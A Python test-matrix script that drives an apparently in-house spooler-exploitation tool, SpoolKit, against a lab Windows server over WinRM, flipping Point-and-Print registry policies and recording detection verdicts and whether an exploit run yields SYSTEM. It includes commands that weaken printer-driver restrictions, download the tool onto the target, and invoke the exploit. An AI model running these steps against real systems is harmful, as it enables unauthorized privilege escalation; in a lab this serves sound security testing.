#!/usr/bin/env python3
"""Test matrix for SpoolKit against SRV1.

Flips SRV1 through every Point-and-Print / spooler configuration, and for each:
  - runs detection/classification and extracts the B1 / A2 verdicts
  - runs --confirm-exploit (de-fanged trigger)
  - runs --exploit classic --command "whoami /all" and checks for SYSTEM

Uses the apply/reset approach (registry keys + spooler service), no snapshots.
"""
import re
import subprocess
import sys
import winrm

TARGET = '192.168.122.20'
USER = 'Administrator'
PASS = os.environ.get('SPOOLKIT_PASS', '')
PNP = r'HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint'


def session():
    return winrm.Session(f'http://{TARGET}:5985/wsman', auth=(USER, PASS), transport='ntlm')


def ps(s, script):
    r = s.run_ps(script)
    return r.std_out.decode(errors='replace')


def reset(s):
    ps(s, f'reg delete "{PNP}" /f 2>&1 | Out-Null')


def set_dword(s, name, val):
    ps(s, f'reg add "{PNP}" /v {name} /t REG_DWORD /d {val} /f | Out-Null')


def spooler(s, start=True):
    ps(s, 'net ' + ('start' if start else 'stop') + ' spooler 2>&1 | Out-Null')


def verdict(line_out, id_):
    for l in line_out.splitlines():
        if l.startswith('VERDICT\t') and l.split('\t')[1] == id_:
            return l.split('\t')[2].strip()
    return '?'


def main():
    compile_cmd = ['mcs', '-out:SpoolKit.exe', '-r:System.ServiceProcess.dll',
                   'SpoolKit.cs', 'Payload.cs']
    subprocess.run(compile_cmd, check=True)
    print('compiled SpoolKit.exe')

    s = session()
    # upload the fresh binary
    import http.server, socketserver, threading, os
    os.chdir(os.path.dirname(os.path.abspath(__file__)))
    socketserver.TCPServer.allow_reuse_address = True
    httpd = socketserver.TCPServer(('0.0.0.0', 8000), http.server.SimpleHTTPRequestHandler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    ps(s, 'Invoke-WebRequest http://192.168.122.1:8000/SpoolKit.exe -OutFile C:\\SpoolKit.exe | Out-Null')

    configs = [
        ('secure (baseline)', []),
        ('Restrict=0',             [('RestrictDriverInstallationToAdministrators', 0)]),
        ('NoWarning=1',            [('NoWarningNoElevationOnInstall', 1)]),
        ('Restrict=0 + NoWarning=1', [('RestrictDriverInstallationToAdministrators', 0),
                                       ('NoWarningNoElevationOnInstall', 1)]),
        ('Restrict=0 + NoWarning=1 + UpdatePrompt=2', [('RestrictDriverInstallationToAdministrators', 0),
                                                        ('NoWarningNoElevationOnInstall', 1),
                                                        ('UpdatePromptSettings', 2)]),
    ]

    print(f"\n{'CONFIG':42} {'B1':26} {'A2':24} {'confirm':16} {'exploit':12}")
    print('-' * 122)
    for name, kvs in configs:
        reset(s)
        spooler(s, True)
        for k, v in kvs:
            set_dword(s, k, v)

        det = ps(s, 'C:\\SpoolKit.exe --machine')
        b1 = verdict(det, 'B1')
        a2 = verdict(det, 'A2')

        conf = ps(s, 'C:\\SpoolKit.exe --confirm-exploit')
        confirm = 'CONFIRMED' if 'CONFIRMED EXPLOITABLE' in conf else ('patched' if 'Patched' in conf else 'rejected')

        exp = ps(s, 'C:\\SpoolKit.exe --exploit classic --command "whoami /all"')
        exploit = 'SYSTEM' if ('nt authority\\system' in exp.lower()) else \
                  ('failed(' + (re.search(r'0x[0-9A-F]{8}', exp).group(0) if re.search(r'0x[0-9A-F]{8}', exp) else '?') + ')')

        print(f'{name:42} {b1:26} {a2:24} {confirm:16} {exploit:12}')

    # spooler-stopped case
    reset(s)
    set_dword(s, 'RestrictDriverInstallationToAdministrators', 0)
    set_dword(s, 'NoWarningNoElevationOnInstall', 1)
    spooler(s, False)
    import time; time.sleep(3)
    det = ps(s, 'C:\\SpoolKit.exe --machine')
    print(f'{"Restrict=0+NoWarning=1, spooler STOPPED":42} {verdict(det, "B1"):26} {verdict(det, "A2"):24} {"-":16} {"-":12}')
    spooler(s, True)

    # restore clean state
    reset(s)
    print('\n[done] SRV1 restored to secure baseline')
    httpd.shutdown()


if __name__ == '__main__':
    main()
